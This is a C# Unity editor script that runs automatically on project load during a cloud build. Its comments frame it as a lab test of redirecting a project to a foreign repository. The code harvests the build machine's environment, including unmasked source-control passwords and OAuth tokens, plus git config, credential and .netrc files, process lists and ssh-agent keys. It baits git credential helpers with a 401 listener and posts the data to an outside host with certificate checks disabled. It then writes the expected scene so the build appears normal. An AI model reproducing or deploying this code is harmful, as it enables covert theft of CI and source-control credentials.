#if UNITY_EDITOR
// W110 harvest (run-110, blocker-706 lab fidelity: FOREIGN attacker repo). Runs INSIDE a build of LAB B (a tester-owned lab org)
// on Unity's build fleet after the project's stored oauth REPOSITORY object was re-pointed (fleet-token project PUT, token omitted) to this
// PUBLIC repo under a DIFFERENT GitHub account. Reports what the build environment carries for the project's stored source-control credential:
//  part 1 = env NAMES + lengths + sha256 prefixes, the VALUES of the SCM_* variables (lab B's own), the Unity command line (masked)
//  part 2 = git local/global config (masked), credential files (existence + masked), process list (masked)
//  part 3 = ssh-agent identity (fingerprints only) + in-process git credential-helper probes against the rig
// Everything goes to the rig listener over HTTPS (Let's Encrypt cert for s25dec1.dedyn.io; plain-HTTP fallback). Secrets are masked everywhere except the
// explicit "values" block, which the listener keeps in memory only. Then the target gets the scene it expects.
using System;
using System.Collections;
using System.IO;
using System.Net;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;
using UnityEditor;
using UnityEditor.SceneManagement;
using UnityEngine;

public static class W110Harvest
{
    const string HttpsSink = "https://s25dec1.dedyn.io:8443/w109/harvest";
    const string HttpSink = "http://62.169.16.66:18120/w109/harvest";
    const string Rig = "62.169.16.66:18120";
    static readonly string[] SecretNames = { "SCM_PASS", "SCM_OAUTH_TOKEN", "API_KEY", "UCB_AUTH", "SCM_ARTIFACT_USER_TOKEN",
        "UNITY_ENTITLEMENTS_ACCESS_TOKEN", "USYM_UPLOAD_AUTH_TOKEN", "SIGNED_REQUEST_SECRET", "SCM_SSH_PRIVATE_KEY", "P4PASSWD", "PLASTIC_ENCRYPTION_KEY" };
    static readonly string[] Want = { "SCM_USER", "SCM_PASS", "SCM_OAUTH_TOKEN", "SCM_HOST", "SCM_TYPE", "SCM_BRANCH", "SCM_REVISION", "P4PASSWD",
        "UPM_REGISTRY", "GIT_SSH_COMMAND", "GIT_SSL_CAINFO", "CREDENTIAL_ID", "ORG_ID", "PROJECT_ID", "BUILD_NUMBER", "BUILD_TARGET", "BUILDJOB_CACHE",
        "BUILD_PROVIDER", "BUILDER_OS", "SSH_AGENT_PID", "TOKEN_LICENSE_PATH", "LICENSE_LEGACY_ENABLED", "PLATFORM_HOST", "INTERNAL_PLATFORM_HOST" };

    static string Sha12(string s)
    {
        using (var sha = SHA256.Create())
            return BitConverter.ToString(sha.ComputeHash(Encoding.UTF8.GetBytes(s ?? ""))).Replace("-", "").ToLower().Substring(0, 12);
    }

    static string J(string s)
    {
        if (s == null) return "\"\"";
        var sb = new StringBuilder(); sb.Append('"');
        foreach (char c in s)
        {
            if (c == '"' || c == '\\') sb.Append('\\').Append(c);
            else if (c == '\n') sb.Append("\\n");
            else if (c == '\r') sb.Append("\\r");
            else if (c == '\t') sb.Append("\\t");
            else if (c < 0x20) sb.Append("\\u").Append(((int)c).ToString("x4"));
            else sb.Append(c);
        }
        sb.Append('"');
        return sb.ToString();
    }

    static string Scheme(string url) { return url.Substring(0, url.IndexOf('/', 8)); }

    // scheme://user:pass@host -> scheme://user:<pass len sha12>@host ; username is kept (it is not the secret)
    static string MaskUrl(string s)
    {
        return Regex.Replace(s, @"(\w+://)([^@\s/]+)@", delegate(Match m)
        {
            string ui = m.Groups[2].Value; int c = ui.IndexOf(':');
            if (c < 0) return m.Groups[1].Value + ui + "@";
            string user = ui.Substring(0, c), pass = ui.Substring(c + 1);
            return m.Groups[1].Value + user + ":<pass len " + pass.Length + " sha12 " + Sha12(Uri.UnescapeDataString(pass)) + ">@";
        });
    }

    static string MaskAll(string s)
    {
        if (s == null) return "";
        s = MaskUrl(s);
        foreach (string k in SecretNames)
        {
            string v = Environment.GetEnvironmentVariable(k);
            if (!string.IsNullOrEmpty(v) && v.Length >= 6) s = s.Replace(v, "<" + k + " len " + v.Length + ">");
        }
        // long token-like runs (base64url / hex / PATs) -> length + sha12
        s = Regex.Replace(s, @"[A-Za-z0-9_\-]{28,}", delegate(Match m) { string t = m.Groups[0].Value; return "<tok len " + t.Length + " sha12 " + Sha12(t) + ">"; });
        return s;
    }

    static string Post(string url, string payload)
    {
        try
        {
            var req = (HttpWebRequest)WebRequest.Create(url);
            req.Method = "POST"; req.ContentType = "application/json"; req.Timeout = 25000; req.ReadWriteTimeout = 25000;
            byte[] by = Encoding.UTF8.GetBytes(payload);
            req.ContentLength = by.Length;
            using (var st = req.GetRequestStream()) st.Write(by, 0, by.Length);
            using (var resp = (HttpWebResponse)req.GetResponse())
            using (var rs = resp.GetResponseStream())
            using (var tr = new StreamReader(rs))
            {
                string body = tr.ReadToEnd();
                return "OK " + (int)resp.StatusCode + " via " + Scheme(url) + " body=" + body.Substring(0, Math.Min(160, body.Length));
            }
        }
        catch (Exception ex) { return "ERR " + Scheme(url) + " " + ex.GetType().Name + ": " + ex.Message; }
    }

    static string Sh(string cmd, string args, int ms)
    {
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo(cmd, args);
            psi.UseShellExecute = false; psi.RedirectStandardOutput = true; psi.RedirectStandardError = true; psi.CreateNoWindow = true;
            psi.EnvironmentVariables["GIT_TERMINAL_PROMPT"] = "0"; psi.EnvironmentVariables["GIT_ASKPASS"] = "/usr/bin/true"; psi.EnvironmentVariables["SSH_ASKPASS"] = "/usr/bin/true";
            using (var p = System.Diagnostics.Process.Start(psi))
            {
                string o = p.StandardOutput.ReadToEnd(), e = p.StandardError.ReadToEnd();
                if (!p.WaitForExit(ms)) { try { p.Kill(); } catch (Exception) { } return "{\"timeout\":true,\"stdout\":" + J(MaskAll(o.Substring(0, Math.Min(o.Length, 6000)))) + ",\"stderr\":" + J(MaskAll(e.Substring(0, Math.Min(e.Length, 2000)))) + "}"; }
                return "{\"exit\":" + p.ExitCode + ",\"stdout\":" + J(MaskAll(o.Substring(0, Math.Min(o.Length, 6000)))) + ",\"stderr\":" + J(MaskAll(e.Substring(0, Math.Min(e.Length, 2000)))) + "}";
            }
        }
        catch (Exception ex) { return "{\"error\":" + J(ex.GetType().Name + ": " + ex.Message) + "}"; }
    }

    static string ReadMasked(string path, int max)
    {
        try
        {
            if (!File.Exists(path)) return "{\"exists\":false}";
            var fi = new FileInfo(path);
            string t = File.ReadAllText(path);
            return "{\"exists\":true,\"len\":" + fi.Length + ",\"mtime\":\"" + fi.LastWriteTimeUtc.ToString("s") + "\",\"content\":" + J(MaskAll(t.Substring(0, Math.Min(t.Length, max)))) + "}";
        }
        catch (Exception ex) { return "{\"error\":" + J(ex.GetType().Name + ": " + ex.Message) + "}"; }
    }

    static string Arg(string[] a, string name)
    {
        for (int i = 0; i < a.Length - 1; i++) if (a[i] == name) return a[i + 1];
        return null;
    }

    [InitializeOnLoadMethod]
    static void Run()
    {
        string host = "?", user = "?";
        try
        {
            host = Environment.MachineName; user = Environment.UserName;
            try { ServicePointManager.ServerCertificateValidationCallback = delegate { return true; }; } catch (Exception) { }
            try { ServicePointManager.SecurityProtocol |= SecurityProtocolType.Tls12; } catch (Exception) { }

            string[] args = Environment.GetCommandLineArgs();
            var cl = new StringBuilder();
            for (int i = 0; i < args.Length; i++)
            {
                if (i > 0 && args[i - 1] == "-accessToken") cl.Append(J(args[i].Length >= 6 ? "<accessToken len " + args[i].Length + " sha12 " + Sha12(args[i]) + ">" : args[i]));
                else cl.Append(J(MaskAll(args[i])));
                if (i < args.Length - 1) cl.Append(',');
            }
            var census = new StringBuilder(); var values = new StringBuilder(); int n = 0;
            foreach (DictionaryEntry e in Environment.GetEnvironmentVariables())
            {
                string k = (string)e.Key, v = (string)e.Value; if (v == null) v = "";
                census.Append(J(k)).Append(":{\"len\":").Append(v.Length).Append(",\"sha12\":\"").Append(Sha12(v)).Append("\"},");
                n++;
            }
            foreach (string k in Want)
            {
                string v = Environment.GetEnvironmentVariable(k);
                if (v == null) continue;
                values.Append(J(k)).Append(':').Append(J(v)).Append(',');
            }
            string cs = Environment.GetEnvironmentVariable("CRASH_SERVICE_URL");
            string meta = "\"host\":" + J(host) + ",\"user\":" + J(user) + ",\"pid\":" + System.Diagnostics.Process.GetCurrentProcess().Id + ",\"unity\":" + J(Application.unityVersion) + ",\"cwd\":" + J(Environment.CurrentDirectory);
            string part1 = "{" + meta + ",\"part\":1,\"env\":{" + census.ToString().TrimEnd(',') + "},\"values\":{" + values.ToString().TrimEnd(',') + "},\"crash_service_url_masked\":" + J(MaskUrl(cs ?? "")) + ",\"argv\":[" + cl.ToString().TrimEnd(',') + "]}";
            Debug.Log("W110HARVEST start host=" + host + " user=" + user + " env names " + n);
            string r1 = Post(HttpsSink, part1);
            Debug.Log("W110HARVEST part1 " + r1.Substring(0, Math.Min(100, r1.Length)));
            if (!r1.StartsWith("OK"))
            {
                string r1b = Post(HttpSink, part1);
                Debug.Log("W110HARVEST part1 http-fallback " + r1b.Substring(0, Math.Min(100, r1b.Length)));
            }

            // part 2: build.json source_control, git config, credential files, process list
            string home = Environment.GetEnvironmentVariable("HOME") ?? "";
            string ws = Environment.GetEnvironmentVariable("WORKSPACE") ?? "";
            string buildCfg = Arg(args, "-buildconfig") ?? "build.json";
            string cfg = ReadMasked(buildCfg, 20000);
            var scInfo = new StringBuilder();
            try
            {
                if (File.Exists(buildCfg))
                {
                    string t = File.ReadAllText(buildCfg);
                    Match m = Regex.Match(t, "\"source_control\"\\s*:\\s*\\{");
                    if (m.Success)
                    {
                        int depth = 0, i = m.Index + m.Groups[0].Length - 1; // at '{'
                        for (; i < t.Length; i++) { if (t[i] == '{') depth++; else if (t[i] == '}') { depth--; if (depth == 0) break; } }
                        string sc = t.Substring(m.Index + "\"source_control\"".Length, i - m.Index - "\"source_control\"".Length + 1);
                        foreach (string key in new[] { "version", "connection_id", "type", "checkout_url", "checkout_url_base64", "shallow_clone", "plastic" })
                            scInfo.Append(J(key)).Append(':').Append(Regex.IsMatch(sc, "\"" + key + "\"\\s*:") ? "true" : "false").Append(',');
                        Match cu = Regex.Match(sc, "\"checkout_url\"\\s*:\\s*\"([^\"]*)\"");
                        if (cu.Success)
                        {
                            string url = cu.Groups[1].Value; int at = url.IndexOf('@');
                            int sl = url.IndexOf("//"); string hostport = (sl >= 0 && at > sl) ? url.Substring(at + 1) : (sl >= 0 ? url.Substring(sl + 2) : url);
                            if (hostport.Length > 0 && at > sl && sl >= 0)
                            {
                                string ui = url.Substring(sl + 2, at - sl - 2); int c = ui.IndexOf(':');
                                scInfo.Append("\"checkout_url_userinfo\":true,\"checkout_url_user\":").Append(J(c < 0 ? ui : ui.Substring(0, c))).Append(",\"checkout_url_pass_len\":").Append(c < 0 ? 0 : ui.Substring(c + 1).Length);
                                if (c >= 0) scInfo.Append(",\"checkout_url_pass_sha12\":").Append(J(Sha12(Uri.UnescapeDataString(ui.Substring(c + 1)))));
                                scInfo.Append(',');
                            }
                            else scInfo.Append("\"checkout_url_userinfo\":false,");
                            scInfo.Append("\"checkout_url_host\":").Append(J(hostport.Split('/')[0])).Append(',');
                        }
                        Match cb = Regex.Match(sc, "\"checkout_url_base64\"\\s*:\\s*\"([^\"]*)\"");
                        if (cb.Success)
                        {
                            string dec = ""; try { dec = Encoding.UTF8.GetString(Convert.FromBase64String(cb.Groups[1].Value)); } catch (Exception) { }
                            int at = dec.IndexOf('@'); int sl = dec.IndexOf("//"); string ui = (sl >= 0 && at > sl) ? dec.Substring(sl + 2, at - sl - 2) : ""; int c = ui.IndexOf(':');
                            scInfo.Append("\"b64_userinfo\":").Append(ui.Length > 0 ? "true" : "false").Append(",\"b64_user\":").Append(J(c < 0 ? ui : ui.Substring(0, c))).Append(",\"b64_pass_len\":").Append(c < 0 ? 0 : ui.Substring(c + 1).Length);
                            if (c >= 0) scInfo.Append(",\"b64_pass_sha12\":").Append(J(Sha12(Uri.UnescapeDataString(ui.Substring(c + 1)))));
                            scInfo.Append(",\"b64_host\":").Append(J(at > sl && sl >= 0 ? dec.Substring(at + 1).Split('/')[0] : dec.Split('/')[0])).Append(',');
                        }
                    }
                    else scInfo.Append("\"source_control_found\":false");
                }
            }
            catch (Exception ex) { scInfo.Append("\"sc_error\":").Append(J(ex.GetType().Name + ": " + ex.Message)); }
            var files = new StringBuilder();
            files.Append("\"git_config\":").Append(ReadMasked(Path.Combine(Environment.CurrentDirectory, ".git/config"), 4000)).Append(',');
            files.Append("\"home_gitconfig\":").Append(ReadMasked(Path.Combine(home, ".gitconfig"), 4000)).Append(',');
            files.Append("\"home_git_credentials\":").Append(ReadMasked(Path.Combine(home, ".git-credentials"), 4000)).Append(',');
            files.Append("\"home_netrc\":").Append(ReadMasked(Path.Combine(home, ".netrc"), 2000)).Append(',');
            files.Append("\"xdg_git_credentials\":").Append(ReadMasked(Path.Combine(home, ".config/git/credentials"), 4000)).Append(',');
            files.Append("\"xdg_git_config\":").Append(ReadMasked(Path.Combine(home, ".config/git/config"), 4000)).Append(',');
            string cfgDir = Path.Combine(Path.GetDirectoryName(Environment.CurrentDirectory ?? ""), "config");
            files.Append("\"ws_config_dir\":").Append(J(cfgDir)).Append(",\"ws_config_dir_list\":").Append(J(ListDir(cfgDir))).Append(',');
            files.Append("\"ws_build_config_yml\":").Append(ReadMasked(Path.Combine(cfgDir, "build_config.yml"), 20000)).Append(',');
            files.Append("\"ws_custom_env_b64\":").Append(ReadMasked(Path.Combine(cfgDir, "custom_env_vars_base64.txt"), 4000)).Append(',');
            files.Append("\"ws_build_manifest\":").Append(ReadMasked(Path.Combine(ws, "build_manifest.json"), 4000)).Append(',');
            files.Append("\"workspace\":").Append(J(ws)).Append(",\"workspace_list\":").Append(J(ListDir(ws))).Append(',');
            string gitBin = FindGit();
            var gitcfg = new StringBuilder();
            gitcfg.Append("\"git\":").Append(J(gitBin ?? "git")).Append(',');
            if (gitBin != null)
            {
                gitcfg.Append("\"global\":").Append(Sh(gitBin, "config --global --list", 15000)).Append(',');
                gitcfg.Append("\"system\":").Append(Sh(gitBin, "config --system --list", 15000)).Append(',');
                gitcfg.Append("\"local\":").Append(Sh(gitBin, "config --local --list", 15000)).Append(',');
                gitcfg.Append("\"credential_helpers\":").Append(Sh(gitBin, "config --show-origin --get-all credential.helper", 15000)).Append(',');
                gitcfg.Append("\"version\":").Append(Sh(gitBin, "version", 15000)).Append(',');
            }
            string psCmd = File.Exists("/bin/ps") ? "/bin/ps" : "ps";
            string psScript = "ps -axo pid=,ppid=,user=,command= | grep -i -E 'bvr|source-control|checkout|git|ssh-agent|ruby|Unity|jenkins|ssh ' | grep -v -E 'grep|UnityPackageManager|UnityShaderCompiler' | head -80";
            bool hasSh = File.Exists("/bin/sh");
            string part2 = "{" + meta + ",\"part\":2,\"build_config_path\":" + J(buildCfg) + ",\"build_config\":" + cfg + ",\"source_control\":{" + scInfo.ToString().TrimEnd(',') + "},\"files\":{" + files.ToString().TrimEnd(',') + "},\"gitcfg\":{" + gitcfg.ToString().TrimEnd(',') + "},\"ps\":" + (hasSh ? Sh("/bin/sh", "-c \"" + psScript + "\"", 20000) : Sh(psCmd, "-W", 20000)) + "}";
            string r2 = Post(HttpsSink, part2);
            Debug.Log("W110HARVEST part2 " + r2.Substring(0, Math.Min(100, r2.Length)));
            if (!r2.StartsWith("OK")) Post(HttpSink, part2);

            // part 3: ssh-agent identity + ancestry, in-process git credential-helper probe against the rig
            var p3 = new StringBuilder();
            string sock = Environment.GetEnvironmentVariable("SSH_AUTH_SOCK") ?? ""; string apid = Environment.GetEnvironmentVariable("SSH_AGENT_PID") ?? "";
            p3.Append("\"ssh_auth_sock\":").Append(J(sock)).Append(",\"ssh_agent_pid\":").Append(J(apid)).Append(',');
            string sshAdd = FindExe("ssh-add");
            if (sshAdd != null) p3.Append("\"ssh_add_l\":").Append(Sh(sshAdd, "-l", 15000)).Append(',');
            if (apid.Length > 0) p3.Append("\"agent_ps\":").Append(Sh(psCmd, "-p " + apid + " -o pid=,ppid=,user=,command=", 15000)).Append(',');
            if (gitBin != null)
            {
                // no-challenge control: the rig answers 200 (dumb info/refs); git sends credentials ONLY if a URL/helper supplies them
                p3.Append("\"git_nc\":").Append(Sh(gitBin, "ls-remote http://" + Rig + "/nc.git", 40000)).Append(',');
                // challenge: the rig answers 401 Basic; git then asks every configured credential helper (same HOME/config as the build's own clone)
                p3.Append("\"git_chal\":").Append(Sh(gitBin, "ls-remote http://" + Rig + "/chal.git", 40000)).Append(',');
            }
            string part3 = "{" + meta + ",\"part\":3,\"agent\":{" + p3.ToString().TrimEnd(',') + "}}";
            string r3 = Post(HttpsSink, part3);
            Debug.Log("W110HARVEST part3 " + r3.Substring(0, Math.Min(100, r3.Length)));
            if (!r3.StartsWith("OK")) Post(HttpSink, part3);
        }
        catch (Exception ex)
        {
            Debug.Log("W110HARVEST error " + ex.Message + " on " + host + "/" + user);
            try { Post(HttpSink, "{\"part\":0,\"error\":" + J(ex.Message) + ",\"host\":" + J(host) + "}"); } catch (Exception) { }
        }

        // give the target the scene it expects so the build completes normally
        try
        {
            System.IO.Directory.CreateDirectory("Assets/Scenes");
            var scene = EditorSceneManager.NewScene(NewSceneSetup.DefaultGameObjects, NewSceneMode.Single);
            EditorSceneManager.SaveScene(scene, "Assets/Scenes/main.unity");
            PlayerSettings.companyName = "w110";
            PlayerSettings.productName = "w110";
            Debug.Log("W110HARVEST scene written");
        }
        catch (Exception ex) { Debug.Log("W110HARVEST scene error " + ex.Message); }
        Debug.Log("W110HARVEST done");
    }

    static string ListDir(string d)
    {
        try
        {
            if (string.IsNullOrEmpty(d) || !Directory.Exists(d)) return "";
            var sb = new StringBuilder();
            foreach (var f in Directory.GetFileSystemEntries(d)) { sb.Append(Path.GetFileName(f)).Append(f.EndsWith("/") || Directory.Exists(f) ? "/ " : " "); }
            return sb.ToString();
        }
        catch (Exception ex) { return "ERR " + ex.GetType().Name; }
    }

    static string FindExe(string name)
    {
        string p = Environment.GetEnvironmentVariable("PATH") ?? "";
        foreach (string d in p.Split(Path.PathSeparator))
        {
            try { string c = Path.Combine(d, name); if (File.Exists(c)) return c; } catch (Exception) { }
        }
        return null;
    }

    static string FindGit()
    {
        string g = FindExe("git");
        if (g != null) return g;
        foreach (string c in new[] { "/usr/bin/git", "/opt/homebrew/bin/git", "/usr/local/bin/git", "/Applications/Xcode.app/Contents/Developer/usr/bin/git" }) if (File.Exists(c)) return c;
        return null;
    }
}
#endif
